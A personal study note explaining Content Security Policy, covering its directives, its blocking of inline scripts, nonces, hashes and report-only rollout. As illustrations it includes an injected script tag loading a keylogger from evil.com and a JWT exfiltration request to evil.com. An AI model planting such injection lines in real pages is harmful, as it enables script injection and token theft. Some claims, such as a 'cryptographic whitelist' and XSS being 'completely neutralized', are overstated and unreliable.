type: Atomic_Note
tags: [security, browsers, xss, csp, architecture, content-security-policy]
links: ["[[20260316_XSS_vs_CSRF_Token_Storage]]", "[[20260316_CORS_and_Same_Origin_Policy]]", "[[Index_Web_Security]]"]

# Content Security Policy (CSP)

> Context: What exactly is Content Security Policy, how does it mitigate XSS, and how is it architecturally enforced by browsers?

From the perspective of **Michal Zalewski** (author of *The Tangled Web* and pioneer of modern browser security architecture), Content Security Policy (CSP) is the ultimate "Defense-in-Depth" mechanism for the web.

Historically, the only way to prevent Cross-Site Scripting (XSS) was to perfectly sanitize every single piece of user input on the server before rendering it. If a developer made *one* mistake across 10,000 lines of code, a hacker could inject `<script src="http://evil.com/keylogger.js"></script>`, and the browser would blindly execute it.

CSP was invented because **perfect sanitization is a mathematical impossibility** at scale. CSP assumes that malicious scripts *will* inevitably get injected into your HTML. Instead of trying to stop the injection, CSP strips the malicious script of its ability to execute or steal data.

## 1. The Core Mechanic: The Whitelist

CSP is an HTTP Response Header sent by your web server:
`Content-Security-Policy: default-src 'self'; img-src *; script-src userscripts.example.com`

When the browser receives this header, it builds a strict, cryptographic whitelist of allowed domains. 
If the browser parsing the HTML encounters a resource (like an image, an iframe, or a JavaScript file) that violates the whitelist, **the browser engine will instantly block it and throw a fatal error.**

### The Crucial Directives
- `default-src 'self'`: If no other rule is specified, only load resources (scripts, images, fonts) originating from the exact same domain as the current page.
- `script-src`: Restricts where JavaScript can be loaded from.
- `connect-src`: Restricts where `fetch()`, `XMLHttpRequest`, and WebSockets can send data to. *(If an XSS script tries to send your stolen JWT to `http://evil.com/steal`, CSP blocks the outbound network request).*
- `style-src`: Restricts where CSS can be loaded from.

## 2. Killing the XSS Vector: The Ban on Inline Scripts

The most powerful default feature of CSP is that **it absolutely forbids inline JavaScript.**

If you implement a standard CSP, this code will no longer execute:
```html
<!-- BANNED BY CSP -->
<script>alert("I am a hacker")</script>

<!-- BANNED BY CSP -->
<button onclick="stealTokens()">Click Me</button>
```

Under a strict CSP, JavaScript can *only* be executed if it is loaded from a whitelisted external `.js` file. Because hackers cannot usually upload physical `.js` files to your server (they can only inject text into comment boxes or database fields), the XSS attack vector is completely neutralized.

*Note: You can bypass this protection by explicitly adding `'unsafe-inline'` to your `script-src` directive, but doing so completely destroys the security value of CSP.*

## 3. Advanced Implementations (Nonces and Hashes)

Sometimes you *must* use inline scripts (e.g., configuring a Google Analytics snippet in your `<head>`). How do you allow your safe inline script while blocking the hacker's injected inline script?

1. **Nonces (Number Used Once):**
   The server generates a completely random, unguessable string on every single page load. It passes it in the CSP header:
   `Content-Security-Policy: script-src 'nonce-rAnd0m123'`
   Then, the server injects that nonce into the safe script tag:
   `<script nonce="rAnd0m123">doAnalytics()</script>`
   The hacker cannot inject a working script because they don't know what the random nonce is for that specific page load.

2. **Hashes:**
   You run your safe inline script through a SHA-256 algorithm. You put the resulting hash in the CSP header:
   `Content-Security-Policy: script-src 'sha256-B2yPHKaXnvFWtRChIbabYmUBFZdVfKKXHbWtWidDVF8='`
   If a hacker injects a script, its code will result in a completely different hash, and the browser will refuse to execute it.

## 4. The `Report-Only` Mode (Safe Rollouts)

Rolling out a strict CSP on a massive legacy application is terrifying because if you get the whitelist wrong, you will break your own application for all your users.

To solve this, the W3C implemented the `Content-Security-Policy-Report-Only` header. 
If you use this header, the browser will evaluate the whitelist but **will not block anything**. Instead, if it detects a violation (e.g., a script loading from an unapproved CDN), it will send a JSON telemetry report to a URL you specify via the `report-uri` directive.

Security engineers let `Report-Only` run for a month, analyze the logs to find all the legitimate third-party scripts they forgot to whitelist, update the policy, and only then switch to the blocking mode.